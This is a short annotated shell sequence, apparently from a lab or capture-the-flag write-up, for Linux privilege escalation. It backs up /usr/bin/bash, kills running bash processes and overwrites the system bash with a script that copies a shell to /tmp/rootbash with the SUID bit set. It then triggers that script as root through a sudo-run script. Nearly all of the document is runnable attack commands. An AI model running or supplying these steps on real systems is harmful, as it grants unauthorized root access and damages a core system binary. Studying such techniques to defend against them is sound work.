# 1. Backup real bash
# What it does: backup the original bash binary to a safe location.
# Why here: preserve a functional shell for use in the hijack script shebang and for later restoration.
cp /usr/bin/bash /tmp/bash.bak

# 2. Switch to sh, kill bash processes
exec sh
pkill -9 bash
lsof /usr/bin/bash

# 3. Overwrite with malicious script
# What it does: replace the real bash with a malicious SUID-creating script.
# Why here: leverage the sudo-run syswatch.sh to execute this script as root.
cat > /usr/bin/bash << 'EOF'
#!/tmp/bash.bak
cp /tmp/bash.bak /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF

# 4. Trigger via sudo
sudo /path/to/vulnerable_script.sh
